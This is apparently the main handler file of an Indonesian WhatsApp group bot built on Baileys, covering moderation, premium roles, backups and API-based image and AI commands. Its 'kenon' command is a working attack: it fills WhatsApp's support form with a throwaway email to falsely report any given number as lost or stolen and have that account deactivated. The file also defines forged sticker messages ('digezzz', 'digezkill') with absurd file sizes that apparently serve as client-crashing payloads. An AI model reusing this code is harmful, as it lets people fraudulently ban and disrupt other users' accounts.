
require('./config')
const { BufferJSON, WA_DEFAULT_EPHEMERAL, downloadContentFromMessage, generateWAMessageFromContent, proto, generateWAMessageContent, generateWAMessage,  prepareWAMessageMedia, areJidsSameUser, getContentType } = require("@whiskeysockets/baileys");
const fs = require("fs");
const util = require("util");
const chalk = require("chalk");
// new module
const axios = require('axios');
const os = require('os');
const toMs = require('ms')
const { exec } = require("child_process");
const speed = require('performance-now');
const { sizeFormatter } = require('human-readable');
const ms = require('parse-ms')
const toMS = require("ms");
const fetch = (...args) => import('node-fetch').then(({default: fetch}) => fetch(...args))
const moment = require('moment-timezone');
const crypto = require("crypto");
const archiver = require('archiver');
const cron = require('node-cron');
//code
let signup = JSON.parse(fs.readFileSync('./src/user.json'))
let ban = JSON.parse(fs.readFileSync('./src/banned.json'))
let isBanned = JSON.parse(fs.readFileSync('./src/banned.json'))
let balanceDB = JSON.parse(fs.readFileSync('./src/balance.json'));
let db_respon_list = JSON.parse(fs.readFileSync('./src/db_list.json'))
let sewa = JSON.parse(fs.readFileSync('./src/sewa.json'));
let panel = JSON.parse(fs.readFileSync('./db/panel/expired.json'));
let ugold = JSON.parse(fs.readFileSync('./src/gold.json'));
let usilver = JSON.parse(fs.readFileSync('./src/silver.json'));
let uprem = JSON.parse(fs.readFileSync('./src/premium.json'));
let upatner = JSON.parse(fs.readFileSync('./src/role/patner.json'));
let limit = JSON.parse(fs.readFileSync('./src/limit.json'));
let glimit = JSON.parse(fs.readFileSync('./src/glimit.json'));
let set_bot = JSON.parse(fs.readFileSync('./src/set_bot.json'));
let opengc = JSON.parse(fs.readFileSync('./src/opengc.json'));
const { 
       addResponList, 
       delResponList, 
       isAlreadyResponList, 
       isAlreadyResponListGroup, 
       sendResponList, 
       updateResponList, 
       getDataResponList
 } = require('../src/function_list')
 const {
  isSetClose,
  addSetClose,
  removeSetClose,
  changeSetClose,
  getTextSetClose,
  isSetLeft,
  addSetLeft,
  removeSetLeft,
  changeSetLeft,
  getTextSetLeft,
  isSetOpen,
  addSetOpen,
  removeSetOpen,
  changeSetOpen,
  getTextSetOpen,
  isSetWelcome,
  addSetWelcome,
  removeSetWelcome,
  changeSetWelcome,
  getTextSetWelcome
} = require("../lib/store")
const calc = require("../lib/calcml")
const {
  smsg,
  fetchJson,
  getBuffer,
  getGroupAdmins,
  normalizePhone,
  TelegraPh,
  msToDate,
  isUrl,
  hitungmundur,
  checkBandwidth,
  runtime
} = require('../lib/simple')
const {
  stalkff,
  stalkml,
} = require('../lib/stalker')
const {
 serialize,
 getRandom,
 sleep,
 resize
 } = require("../lib/myfunc");
const { 
isLimit, 
limitAdd, 
getLimit, 
giveLimit, 
addBalance, 
kurangBalance, 
getBalance, 
isGame, 
gameAdd, 
givegame, 
cekGLimit
 } = require("../lib/limit");
 const { 
isSetBot, 
addSetBot, 
removeSetBot, 
changeSetBot, 
getTextSetBot
 } = require('../lib/setbot');
const _gold = require("../lib/gold")
const _silver = require("../lib/silver")
const _prem = require("../lib/premium")
const _patner = require("../lib/patner")
const _sewa = require("../lib/sewa");
const { 
UploadFileUgu, 
webp2mp4File, 
 } = require('./uploader')
require('./menu')
// is function
const formatp = sizeFormatter({
  std: 'JEDEC', //'SI' = default | 'IEC' | 'JEDEC'
  decimalPlaces: 2,
  keepTrailingZeroes: false,
  render: (literal, symbol) => `${literal} ${symbol}B`,
})


const jsonformat = (string) => {
  return JSON.stringify(string, null, 2)
}

module.exports = vler = async (dica, m, chatUpdate, store, set_welcome_db, set_left_db, set_open, set_close, antilink, antiwame, antilink2, antiwame2, simisimi, _welcome, _left) => {
  try {
    var body =
    m.mtype === "conversation"
    ? m.message.conversation
    : m.mtype == "imageMessage"
    ? m.message.imageMessage.caption
    : m.mtype == "videoMessage"
        ? m.message.videoMessage.caption
        : m.mtype == "extendedTextMessage"
        ? m.message.extendedTextMessage.text
        : m.mtype == "buttonsResponseMessage"
        ? m.message.buttonsResponseMessage.selectedButtonId
        : m.mtype == "listResponseMessage"
        ? m.message.listResponseMessage.singleSelectReply.selectedRowId
        : m.mtype == "templateButtonReplyMessage"
        ? m.message.templateButtonReplyMessage.selectedId
        : m.mtype === "messageContextInfo"
        ? m.message.buttonsResponseMessage?.selectedButtonId || m.message.listResponseMessage?.singleSelectReply.selectedRowId || m.text
        : "";
  
    body = (body != null && typeof body === 'string') ? body : '';
    var budy = (typeof m.text == 'string' ? m.text : '')
    // var prefix = /^[\\/!#.]/gi.test(body) ? body.match(/^[\\/!#.]/gi) : "/"
    var prefix = /^[\\/!#.]/gi.test(body) ? body.match(/^[\\/!#.]/gi) : "/";
    var prefix2 = /^[\\/!#.]/gi.test(body) ? body.match(/^[\\/!#.]/gi) : "";
    const prefixStr = (Array.isArray(prefix) ? prefix[0] : prefix) || "/";
    const isCmd2 = body.startsWith(prefixStr);
    const chath = (m.mtype === 'conversation' && m.message.conversation) ? m.message.conversation : (m.mtype == 'imageMessage') && m.message.imageMessage.caption ? m.message.imageMessage.caption : (m.mtype == 'documentMessage') && m.message.documentMessage.caption ? m.message.documentMessage.caption : (m.mtype == 'videoMessage') && m.message.videoMessage.caption ? m.message.videoMessage.caption : (m.mtype == 'extendedTextMessage') && m.message.extendedTextMessage.text ? m.message.extendedTextMessage.text : (m.mtype == 'buttonsResponseMessage' && m.message.buttonsResponseMessage.selectedButtonId) ? m.message.buttonsResponseMessage.selectedButtonId : (m.mtype == 'templateButtonReplyMessage') && m.message.templateButtonReplyMessage.selectedId ? m.message.templateButtonReplyMessage.selectedId : (m.mtype == "listResponseMessage") ? m.message.listResponseMessage.singleSelectReply.selectedRowId : (m.mtype == "messageContextInfo") ? m.message.listResponseMessage.singleSelectReply.selectedRowId : ''
    const command = body.replace(prefixStr, "").trim().split(/ +/).shift().toLowerCase();
    const args = body.trim().split(/ +/).slice(1);
    const pushname = m.pushName || "No Name";
    const botNumber = await dica.decodeJid(dica.user.id);
    const senderNormalized = normalizePhone(m.sender);
    const ownerJids = [botNumber, ...(global.owner || [])].map(v => normalizePhone(v));
    const itsMeDica = senderNormalized && ownerJids.includes(senderNormalized);
    const isBanned = ban.includes(m.sender)    
    const itsMe = m.sender == botNumber ? true : false;
    let text = (q = args.join(" "));
    const fatkuns = (m.quoted || m)
    const quoted = (fatkuns.mtype == 'buttonsMessage') ? fatkuns[Object.keys(fatkuns)[1]] : (fatkuns.mtype == 'templateMessage') ? fatkuns.hydratedTemplate[Object.keys(fatkuns.hydratedTemplate)[1]] : (fatkuns.mtype == 'product') ? fatkuns[Object.keys(fatkuns)[0]] : m.quoted ? m.quoted : m
    const mime = (quoted.msg || quoted).mimetype || ''
    const qmsg = (quoted.msg || quoted)
    const arg = budy.trim().substring(budy.indexOf(" ") + 1);
    const arg1 = arg.trim().substring(arg.indexOf(" ") + 1);
    const tanggal = moment().tz("Asia/Jakarta").format("ll")
    const tanggal2 = moment().tz("Asia/Jakarta").locale("id").format("ll")
    const wayah = moment.tz('asia/jakarta').format('HH:mm:ss z')
    const jam = moment.tz('asia/jakarta').format('HH:mm:ss')
    const time2 = moment().tz('Asia/Jakarta').format('HH:mm:ss')
	if(time2 < "23:59:00"){
        var ucapanWaktu = 'Selamat Malam'
}
        if(time2 < "19:00:00"){
        var ucapanWaktu = 'Selamat Petang'
}
        if(time2 < "18:00:00"){
        var ucapanWaktu = 'Selamat Sore'
}
        if(time2 < "15:00:00"){
        var ucapanWaktu = 'Selamat Siang️'
}
        if(time2 < "11:00:00"){
        var ucapanWaktu = 'Selamat Pagi'
}
        if(time2 < "05:00:00"){
        var ucapanWaktu = 'Selamat Malam'
}
    var myDays = ['Minggu', 'Senin', 'Selasa', 'Rabu', 'Kamis', 'Jumat', 'Sabtu'];
	var date = new Date();
	var thisDay = date.getDay(),
    thisDay = myDays[thisDay];  
    
    const from = m.chat;
    const reply = m.reply;
    const sender = m.sender;
    const mek = chatUpdate.messages[0];  
    const limitCount = limite.limitCount
	const type = getContentType(m.message)
    const quotedType = getContentType(m.message?.extendedTextMessage?.contextInfo?.quotedMessage) || null
    if (type == 'ephemeralMessage') {
        m.message = m.message.ephemeralMessage.message
        m.message = m.message.ephemeralMessage.message.viewOnceMessage
    }
    if (type == 'viewOnceMessage') {
        m.message = m.message.viewOnceMessage.message
    }

    const mentionByTag = type == "extendedTextMessage" && m.message.extendedTextMessage.contextInfo != null ? m.message.extendedTextMessage.contextInfo.mentionedJid : []
    const mentionByReply = type == "extendedTextMessage" && m.message.extendedTextMessage.contextInfo != null ? m.message.extendedTextMessage.contextInfo.participant || "" : ""
    const mention = typeof(mentionByTag) == 'string' ? [mentionByTag] : mentionByTag
    mention != undefined ? mention.push(mentionByReply) : []
    const mentionUser = mention != undefined ? mention.filter(n => n) : []
    let mentioned = m.message?.extendedTextMessage?.contextInfo?.mentionedJid || []
      
    const isImage = type == 'imageMessage'
    const isVideo = type == 'videoMessage'
    const isAudio = type == 'audioMessage'
    const isSticker = type == 'stickerMessage'
    const isContact = type == 'contactMessage'
    const isLocation = type == 'locationMessage'

    const isQuoted = type == 'extendedTextMessage'
    const isQuotedImage = isQuoted && quotedType == 'imageMessage'
    const isQuotedVideo = isQuoted && quotedType == 'videoMessage'
    const isQuotedAudio = isQuoted && quotedType == 'audioMessage'
    const isQuotedSticker = isQuoted && quotedType == 'stickerMessage'
    const isQuotedContact = isQuoted && quotedType == 'contactMessage'
    const isQuotedLocation = isQuoted && quotedType == 'locationMessage'
    const isAntiLink = antilink.includes(m.chat) ? true : false
    const isSimi = simisimi.includes(m.chat) ? true : false
    const isAntiWame = antiwame.includes(m.chat) ? true : false
    const isAntiLink2 = antilink2.includes(m.chat) ? true : false
    const isAntiWame2 = antiwame2.includes(m.chat) ? true : false
    const isWelcome = _welcome.includes(m.chat) ? true : false
    const isLeft = _left.includes(m.chat) ? true : false
    const vipList = JSON.parse(fs.readFileSync('src/role/vip.json', 'utf8'));
    const isGOLD = vipList.includes(m.sender);
    const vvipList = JSON.parse(fs.readFileSync('src/role/vvip.json', 'utf8'));
    const isSILVER = vvipList.includes(m.sender);
    const patnerList = JSON.parse(fs.readFileSync('src/role/patner.json', 'utf8'));
     const isPATNER = patnerList.includes(m.sender);
    const isSewa = _sewa.checkSewaGroup(from, sewa) ? true : false
const Input = mentionUser[0] ? mentionUser[0] : Number(args[0]) + '@s.whatsapp.net';

    async function getGcName(groupID) {
    try {
        let data_name = await dica.groupMetadata(groupID);
        return data_name.subject;
    } catch (err) {
        return '*Group Tidak Ada*';
    }
}

if (m.message) {
    try {
        await dica.readMessages([m.key]); 
        const jakartaTime = new Date().toLocaleString('en-US', { timeZone: 'Asia/Jakarta' });
        const groupName = m.isGroup ? await getGcName(m.chat) : m.chat.split('@')[0]; 
        console.log(
            chalk.black(chalk.bgWhite('[ CMD ]')),
            chalk.black(chalk.bgGreen(jakartaTime)),
            chalk.black(chalk.bgBlue(budy || m.mtype)) + '\n' +
            chalk.magenta('=> From'), chalk.green(pushname),
            chalk.yellow(sender.split('@')[0]) + '\n' +
            chalk.blueBright('=> In'), chalk.green(m.isGroup ? 'Groups ' + groupName : 'Chat Pribadi ' + groupName)
        );
    } catch (error) {
        console.error(chalk.red('Error:', error));
    }
}
var isPremium = itsMeDica ? true : isPATNER ? true : isSILVER? true : isGOLD ? true : _prem.checkPremiumUser(m.sender, uprem) ? true : false
  
  function toLvl(input) {
  if (typeof input === 'number') {
    return (input / 100) + 1;
  } else if (typeof input === 'string') {
    const inputNumber = parseFloat(input.replace(',', '.'));
    if (!isNaN(inputNumber)) {
      return (inputNumber / 100) + 1;
    }
  }
  return "Masukan tidak valid";
}
function createZipArchive() {
  const output = fs.createWriteStream('backup.zip');
  const archive = archiver('zip', { zlib: { level: 9 } });

  output.on('close', () => {
    console.log(`Berhasil mengompres ${archive.pointer()} total byte`);
   dica.sendFile(`${global.ownerr}@s.whatsapp.net`, 'backup.zip', 'backup', `Backup: ${tanggal}`);
  });

  archive.on('error', (err) => {
    throw err;
  });

  archive.pipe(output);
  const foldersToArchive = ['src', 'db', 'session', 'setting', 'lib', 'image'];

  foldersToArchive.forEach((folder) => {
    archive.directory(folder, folder);
  });

  archive.finalize();
}

    async function downloadAndSaveMediaMessage (type_file, path_file) {
        	if (type_file === 'image') {
                var stream = await downloadContentFromMessage(m.message.imageMessage || m.message.extendedTextMessage?.contextInfo.quotedMessage.imageMessage, 'image')
                let buffer = Buffer.from([])
                for await(const chunk of stream) {
                	buffer = Buffer.concat([buffer, chunk])
                }
                fs.writeFileSync(path_file, buffer)
                return path_file
        	} else if (type_file === 'video') {
                var stream = await downloadContentFromMessage(m.message.videoMessage || m.message.extendedTextMessage?.contextInfo.quotedMessage.videoMessage, 'video')
                let buffer = Buffer.from([])
                for await(const chunk of stream) {
                	buffer = Buffer.concat([buffer, chunk])
                }
                fs.writeFileSync(path_file, buffer)
                return path_file
        	} else if (type_file === 'sticker') {
                var stream = await downloadContentFromMessage(m.message.stickerMessage || m.message.extendedTextMessage?.contextInfo.quotedMessage.stickerMessage, 'sticker')
                let buffer = Buffer.from([])
                for await(const chunk of stream) {
                	buffer = Buffer.concat([buffer, chunk])
                }
                fs.writeFileSync(path_file, buffer)
                return path_file
        	} else if (type_file === 'audio') {
                var stream = await downloadContentFromMessage(m.message.audioMessage || m.message.extendedTextMessage?.contextInfo.quotedMessage.audioMessage, 'audio')
                let buffer = Buffer.from([])
                for await(const chunk of stream) {
                	buffer = Buffer.concat([buffer, chunk])
                }
                fs.writeFileSync(path_file, buffer)
                return path_file
        	}
        }
        function mentions(teks, mems = [], id) {
          if (id == null || id == undefined || id == false) {
          let res = dica.sendMessage(from, { text: teks, mentions: mems })
          return res } else { let res = dica.sendMessage(from, { text: teks, mentions: mems }, { quoted: m })
          return res}}
          
    // Group
    const groupMetadata = m.isGroup ? await dica.groupMetadata(m.chat).catch((e) => {}) : "";
    const groupName = m.isGroup ? groupMetadata.subject : "";
    const participants = m.isGroup ? (groupMetadata?.participants || []) : []
    const groupAdmins = m.isGroup ? await getGroupAdmins(participants) : []
    const isGroup = m.isGroup
    const botNumNorm = normalizePhone(botNumber);
    const isBotAdminFromList = m.isGroup && participants.some(p => {
      const pid = p?.id || p;
      return pid && normalizePhone(pid) === botNumNorm && (p?.admin === 'admin' || p?.admin === 'superadmin');
    });
    const isBotAdmins = m.isGroup && (isBotAdminFromList || groupAdmins.some(jid => normalizePhone(jid) === botNumNorm));
    const isAdmins = m.isGroup && groupAdmins.some(jid => normalizePhone(jid) === senderNormalized);
    const isUser = signup.includes(sender)
    
    
    const digezzz = { 
key: {
fromMe: [], 
participant: "0@s.whatsapp.net", ...(from ? { remoteJid: "" } : {}) 
},

'message': {
 "stickerMessage": {
"url": "https://mmg.whatsapp.net/d/f/At6EVDFyEc1w_uTN5aOC6eCr-ID6LEkQYNw6btYWG75v.enc",
"fileSha256": "YEkt1kHkOx7vfb57mhnFsiu6ksRDxNzRBAxqZ5O461U=",
"fileEncSha256": "9ryK8ZNEb3k3CXA0X89UjCiaHAoovwYoX7Ml1tzDRl8=",
"mediaKey": "nY85saH7JH45mqINzocyAWSszwHqJFm0M0NvL7eyIDM=",
"mimetype": "image/webp",
"height": 40,
"width": 40,
"directPath": "/v/t62.7118-24/19433981_407048238051891_5533188357877463200_n.enc?ccb=11-4&oh=01_AVwXO525CP-5rmcfl6wgs6x9pkGaO6deOX4l6pmvZBGD-A&oe=62ECA781",
"fileLength": "99999999",
"mediaKeyTimestamp": "16572901099967",
        'isAnimated': []
}}}
const digezkill = { 
key: {
fromMe: [], 
participant: "0@s.whatsapp.net", ...(from ? { remoteJid: "" } : {}) 
},

'message': {
 "stickerMessage": {
"url": "https://mmg.whatsapp.net/d/f/At6EVDFyEc1w_uTN5aOC6eCr-ID6LEkQYNw6btYWG75v.enc",
"fileSha256": "YEkt1kHkOx7vfb57mhnFsiu6ksRDxNzRBAxqZ5O461U=",
"fileEncSha256": "9ryK8ZNEb3k3CXA0X89UjCiaHAoovwYoX7Ml1tzDRl8=",
"mediaKey": "nY85saH7JH45mqINzocyAWSszwHqJFm0M0NvL7eyIDM=",
"mimetype": "image/webp",
"height": 80,
"width": 80,
"directPath": "/v/t62.7118-24/19433981_407048238051891_5533188357877463200_n.enc?ccb=11-4&oh=01_AVwXO525CP-5rmcfl6wgs6x9pkGaO6deOX4l6pmvZBGD-A&oe=62ECA781",
"fileLength": "99999999999999999",
"mediaKeyTimestamp": "16572901099967",
        'isAnimated': []
}}}
//━━━━━━━━━━━━━━━[ ANTILINK ]━━━━━━━━━━━━━━━━━//
        if (isGroup && isAntiLink){
            if (chath.includes(`https://chat.whatsapp.com`)) {
              reply(`🛡 *GROUP LINK DETECTOR* 🛡\n\nBudayakan baca Deskribsi mas, mari saling menghargai`)
              if (!isBotAdmins) return reply(`Upsss... gajadi, bot bukan admin`)
              let gclink = (`https://chat.whatsapp.com/` + await dica.groupInviteCode(m.chat))
              let isLinkThisGc = new RegExp(gclink, 'i')
              let isgclink = isLinkThisGc.test(m.text)
              if (isgclink) return reply(`Upsss... gak jadi, untung link gc sendiri`)
              if (isAdmins) return reply(`Upsss... gak jadi, kasian adminnya klo di kick`)
              if (itsMeDica) return reply(`Upsss... gak jadi, kasian owner ku klo di kick`)
                await dica.sendMessage(from, { delete: m.key })
                
                let number = sender
      dica.groupParticipantsUpdate(from, [number], "remove")
            }
        }    
        if (isAntiLink2) {
          if (budy.match(`chat.whatsapp.com`)) {
              if (!isBotAdmins) return //reply(`Upsss... gajadi, bot bukan admin`)
              let gclink = (`https://chat.whatsapp.com/` + await dica.groupInviteCode(m.chat))
              let isLinkThisGc = new RegExp(gclink, 'i')
              let isgclink = isLinkThisGc.test(m.text)
              if (isgclink) return //reply(`Upsss... gak jadi, untung link gc sendiri`)
              if (isAdmins) return //reply(`Upsss... gak jadi, kasian adminnya klo di kick`)
              if (itsMeDica) return //reply(`Upsss... gak jadi, kasian owner ku klo di kick`)
              if (m.key.fromMe) return //reply(`Upsss... gak jadi, kasian owner ku klo di kick`)
              await dica.sendMessage(m.chat, {
                  delete: {
                      remoteJid: m.chat,

                      fromMe: false,
                      id: m.key.id,
                      participant: m.key.participant
                  }
              })
          }
      }
      if (isAntiWame) {
          if (budy.match(`wa.me/`)) {
              reply(`*「 ANTI WA ME 」*\n\nWa Me detected, maaf kamu akan di kick !`)
              if (!isBotAdmins) return reply(`Upsss... gajadi, bot bukan admin`)
          
              if (m.key.fromMe) return reply(`Upsss... gak jadi, kasian owner ku klo di kick`)
              await dica.sendMessage(m.chat, {
                  delete: {
                      remoteJid: m.chat,

                      fromMe: false,
                      id: m.key.id,
                      participant: m.key.participant
                  }
              })
                  if (isAdmins) return reply(`admin dongo`)
              if (itsMeDica) return reply(`owner dongo`)
              dica.groupParticipantsUpdate(m.chat, [m.sender], 'remove')
          }
      }
      if (isAntiWame2) {
          if (budy.match(`wa.me/`)) {
              if (!isBotAdmins) return //reply(`Upsss... gajadi, bot bukan admin`)
              if (isAdmins) return //reply(`Upsss... gak jadi, kasian adminnya klo di kick`)
              if (itsMeDica) return //reply(`Upsss... gak jadi, kasian owner ku klo di kick`)
              if (m.key.fromMe) return //reply(`Upsss... gak jadi, kasian owner ku klo di kick`)
              await dica.sendMessage(m.chat, {
                  delete: {
                      remoteJid: m.chat,

                      fromMe: false,
                      id: m.key.id,
                      participant: m.key.participant
                  }
              })
          }
      }
      
    // Push Message To Console
    let argsLog = budy.length > 30 ? `${q.substring(0, 30)}...` : budy;
    if ((budy) && ["bot", "Bot", "Bit"].includes(budy) && !isCmd2) {
if (!isGroup) return 
const getTextBot = getTextSetBot(from, set_bot);
if (getTextBot !== undefined) {
dica.sendMessage(from, { text: getTextBot })
} else {
dica.sendMessage(from, { text: `Bot sudah aktif🌹` })
}
}
if (budy.toLowerCase() === 'p') {
if (!isAdmins || !m.quoted || !isGroup) return
  let proses = `O━• Transaksi Pending •━O\n\n\`\`\`📆 TANGGAL : ${tanggal}\n⌚ JAM     : ${wayah}\n✨ STATUS  : Pending\`\`\`\n\n📝 Catatan : ${m.quoted.text}\n\nPesanan @${m.quoted.sender.split("@")[0]} sedang di proses!\n\n━O━O━••••••••••••━O━O━`
  mentions(proses, [m.quoted.sender], true)
} 
if (budy.toLowerCase() === 'd'){
if (!isAdmins || !m.quoted || !isGroup) return
let sukses = `O━• Transaksi Sukses •━O\n\n\`\`\`📆 TANGGAL : ${tanggal}\n⌚ JAM     : ${wayah}\n✨ STATUS  : Berhasil\`\`\`\n\nTerimakasih atas orderannya @${m.quoted.sender.split("@")[0]}🙏\n\n━O━O━••••••••••••━O━O━`
mentions(sukses, [m.quoted.sender], true)
}
    // Jika ada user
    if (isCmd2 && !isUser) {
      signup.push(sender)
      fs.writeFileSync('./src/user.json', JSON.stringify(signup, null, 2))
    }
    function removeSpaceFromString(text) {
      return text.replace(/\s+/g, '');
    }
function toRupiah(angka) {
  var angkaStr = angka.toString();
  var angkaTanpaKoma = angkaStr.split('.')[0];
  var angkaRev = angkaTanpaKoma.toString().split('').reverse().join('');
  var rupiah = '';
for (var i = 0; i < angkaRev.length; i++) {
if (i % 3 == 0) rupiah += angkaRev.substr(i, 3) + '.';
}
return '' + rupiah.split('', rupiah.length - 1).reverse().join('');
}


if (!isCmd2 && m.isGroup && isAlreadyResponList(from, budy.toLowerCase(), db_respon_list)) {
  const budyLower = budy.toLowerCase();

  var get_data_respon = getDataResponList(from, budyLower, db_respon_list);

  if (get_data_respon.isImage === false) {
      dica.sendMessage(from, { text: sendResponList(from, budyLower, db_respon_list) }, {
          quoted: m
      });
  } else {
      dica.sendMessage(from, { image: await getBuffer(get_data_respon.image_url), caption: get_data_respon.response }, {
          quoted: m
      });
  }
}
//cornsjob role
_sewa.expiredCheck(dica, sewa)    
_prem.expiredCheck(dica, uprem)        
setInterval(() => {
        for (let i of Object.values(opengc)) {
            if (Date.now() >= i.time) {
                dica.groupSettingUpdate(i.id, "not_announcement")
                .then((res) =>
                dica.sendMessage(i.id, { text: `Waktu Jeda Telah Selesai` }))
                .catch((err) =>
                dica.sendMessage(i.id, { text: 'Error' }))
                delete opengc[i.id]
                fs.writeFileSync('./src/opengc.json', JSON.stringify(opengc))
            }
        }
    }, 1000)
    cron.schedule('0 0 * * *', () => {
      createZipArchive();
    });
    moment.tz.setDefault('Asia/Jakarta');
//batas cornsjob role
  
    switch (command) {
      //━━━━━━━━━━━━━━━[ CASE NYA ]━━━━━━━━━━━━━━━━━//      

        case 'owner':
          case 'creator': {
              dica.sendContact(m.chat, global.owner, m)
          }
          break

//━━━━━━━━━━━━━━━[ FITUR TAMBAHAN ]━━━━━━━━━━━━━━━━━//              
      case 'restart': {
      if (!itsMeDica) return m.reply(mess.owner)
      await m.reply(`_Restarting ${packname}_`)
      try{
        await dica.sendMessage(from, {text: "*_Succes_*"})
        await sleep(3000)
        exec(`npm start`)
      } catch (err) {
        exec(`node index.js`)
        await sleep(4000)
        m.reply('*_Sukses_*')
      }
    }
      break;
    
    case 'join': {
      if (isBanned) return m.reply(`*You Have Been Banned*`)
      if (!itsMeDica) throw mess.owner
      if (!text) throw 'Masukkan Link Group!'
      if (!isUrl(args[0]) && !args[0].includes('whatsapp.com')) throw 'Link Invalid!'
      m.reply(mess.wait)
      let result = args[0].split('https://chat.whatsapp.com/')[1]
      await dica.groupAcceptInvite(result).then((res) => m.reply("Done")).catch((err) => m.reply(jsonformat(err)))
  }
  break;
  case 'block': {
    if (isBanned) return m.reply(`*You Have Been Banned*`)
    if (!itsMeDica) throw mess.owner
    let users = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : text.replace(/[^0-9]/g, '')+'@s.whatsapp.net'
    await dica.updateBlockStatus(users, 'block').then((res) => m.reply("Done")).catch((err) => m.reply(jsonformat(err)))
}
  break;
  case 'unblock': {
    if (isBanned) return m.reply(`*You Have Been Banned*`)
		if (!itsMeDica) throw mess.owner
		let users = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : text.replace(/[^0-9]/g, '')+'@s.whatsapp.net'
		await dica.updateBlockStatus(users, 'unblock').then((res) => m.reply("Done")).catch((err) => m.reply(jsonformat(err)))
	}
    break;
	case "listuser" :
  if (!itsMeDica) throw mess.owner
  teks = '*_List User :)_*\n\n'
  for (let pengguna of signup) {
    teks += `- ${pengguna.split('@')[0]}\n`
  }
  teks += `\n*_Total User : ${signup.length}_*`
  dica.sendMessage(m.chat, { text: teks.trim() }, 'extendedTextMessage', { quoted: m, contextInfo: { "mentionedJid": signup } })
break;              

//✄┈┈┈⟬ *FITUR PREMIUM* ⟭ •

case 'kenon':
m.reply('Kamu Mau ? :)')
let cekno = await dica.onWhatsApp(Input)
if (cekno.length == 0) return m.reply(`Peserta tersebut Sudah Tidak Terdaftar Di WhatsApp`)
var targetnya = m.sender.split('@')[0]
  var axioss = require ("axios")
  let ntah = await axioss.get("https://www.whatsapp.com/contact/noclient/")
let email = await axioss.get("https://www.1secmail.com/api/v1/?action=genRandomMailbox&count=1")
let cookie = ntah.headers["set-cookie"].join("; ")
const cheerio = require('cheerio');
let $ = cheerio.load(ntah.data)
let $form = $("form");
let url = new URL($form.attr("action"), "https://www.whatsapp.com").href
let form = new URLSearchParams()
form.append("jazoest", $form.find("input[name=jazoest]").val())
form.append("lsd", $form.find("input[name=lsd]").val())
form.append("step", "submit")
form.append("country_selector", "ID")
form.append("phone_number", q)
form.append("email", email.data[0])
form.append("email_confirm", email.data[0])
form.append("platform", "ANDROID")
form.append("your_message", "Verloren/gestohlen: Bitte deaktivieren Sie mein Konto")
form.append("__user", "0")
form.append("__a", "1")
form.append("__csr", "")
form.append("__req", "8")
form.append("__hs", "19531.BP:whatsapp_www_pkg.2.0.0.0.0")
form.append("dpr", "1")
form.append("__ccg", "UNKNOWN")
form.append("__rev", "1007735016")
form.append("__comment_req", "0")
let res = await axioss({
  url,
  method: "POST",
  data: form,
  headers: {
    cookie
  }
})
dica.sendMessage(from, { text: util.format(res.data)}, {quoted : m})
break
case 'remini':
case 'upscale': case 'hdr': {
  if (!isImage && !isQuotedImage) {
    return reply(`Kirim gambar lalu reply ${prefix + command} atau tag gambar yang sudah dikirim`);
  }
  
  reply(mess.wait);
  
  try {
    let ahah = await dica.downloadAndSaveMediaMessage(quoted, `./image/${m.sender.split('@')[0]}.jpg`);
    let memey = await TelegraPh(ahah);
    let get_result = await getBuffer(`https://api.lolhuman.xyz/api/upscale?apikey=${global.lolkey}&img=${memey}`);
    
    dica.sendMessage(from, { image: get_result, caption: `*Done converter HD*` }, { quoted: m });
    fs.unlinkSync(ahah);
  } catch (err) {
    console.log(err);
    reply('Terjadi kesalahan, coba lagi nanti');
  }
}

break;

case 'ai':
case 'openai': {
	if (!text) {
  const randomSentences = [
    "Hai, ada yang bisa aku bantu?",
    "Apa kabar? Ada yang bisa aku bantu hari ini?",
    "Selamat datang! Ada yang ingin kamu tanyakan?",
    "Halo! Aku siap menjawab pertanyaanmu. Apa yang ingin kamu tanyakan?",
    "Ada yang ingin ditanyakan? Aku di sini untuk membantu!",
    "Hai, ada yang ingin kamu diskusikan? Aku siap membantu.",
    "Apakah ada pertanyaan menarik yang ingin kamu ajukan?",
    "Selamat datang di layanan kami! Ada yang ingin kamu tanyakan?",
    "Halo! Jangan ragu untuk mengajukan pertanyaanmu. Aku siap membantu!",
    "Apa yang ingin kamu ketahui hari ini? Tanyakan saja!"
  ];

  const randomIndex = Math.floor(Math.random() * randomSentences.length);
  const randomResponse = randomSentences[randomIndex];

  return reply(randomResponse);
}
  
  fetch(`https://api.lolhuman.xyz/api/openai?apikey=${global.lolkey}&text=${encodeURIComponent(text)}&user=user-unique-id`)
    .then(res => res.json())
    .then(data => {
      reply(data.result)
    })
    .catch(err => {
      console.error(err)
      reply(`Terjadi kesalahan saat meminta respon AI. Silakan coba lagi nanti.`)
    })
  }
  break
  
  
  case 'jadianime':
case 'jadiwibu':{
if (!isImage && !isQuotedImage) return reply(`Kirim gambar lalu reply ${prefix + command} atau tag gambar yang sudah dikirim`)

try{
let ahah = await dica.downloadAndSaveMediaMessage(quoted, `./image/${m.sender.split('@')[0]}.jpg`)
let Lana = await TelegraPh(ahah)
let get_result = await getBuffer(`https://api.lolhuman.xyz/api/imagetoanime?apikey=${global.lolkey}&img=${Lana}`)
dica.sendMessage(from, {image: get_result, caption: `*Nih Kamu jadi Anime*`}, { quoted: m })
fs.unlinkSync(ahah) 
}catch(err){
console.log((err) => reply('Error coba lagi kontol'))
}
}
break
  
  
//✄┈┈┈⟬ *FITUR GROUP* ⟭ •
case 'linkgroup': case 'linkgc': {
    if (!m.isGroup) return reply(mess.group)
    let response = await dica.groupInviteCode(m.chat)
    dica.sendText(m.chat, `*Ini kak link nya*\n\nhttps://chat.whatsapp.com/${response}\n\n»» Link Group : ${groupMetadata.subject}`, m, { detectLink: true })
            }
break;
      case 'listonline': case 'liston': {
      	if (!m.isGroup) return reply(mess.group)
        let id = args && /\d+\-\d+@g.us/.test(args[0]) ? args[0] : m.chat
        let online = [...Object.keys(store.presences[id]), botNumber]
        dica.sendText(m.chat, 'List Online:\n\n' + online.map(v => '⭔ @' + v.replace(/@.+/, '')).join`\n`, m, { mentions: online })
 }
      break;
    case 'tagall': {
      if (isBanned) return m.reply(`*You Have Been Banned*`)
      if (!m.isGroup) throw mess.group
      if (!isBotAdmins) throw mess.botAdmin
      if (!isAdmins) throw mess.admin
let teks = `══✪〘 *👥 Tag All* 〙✪══

➲ *Pesan : ${q ? q : 'kosong'}*\n\n`
      for (let mem of participants) {
      teks += `⭔ @${mem.id.split('@')[0]}\n`
      }
      dica.sendMessage(m.chat, { text: teks, mentions: participants.map(a => a.id) }, { quoted: m })
      }
      break;
      
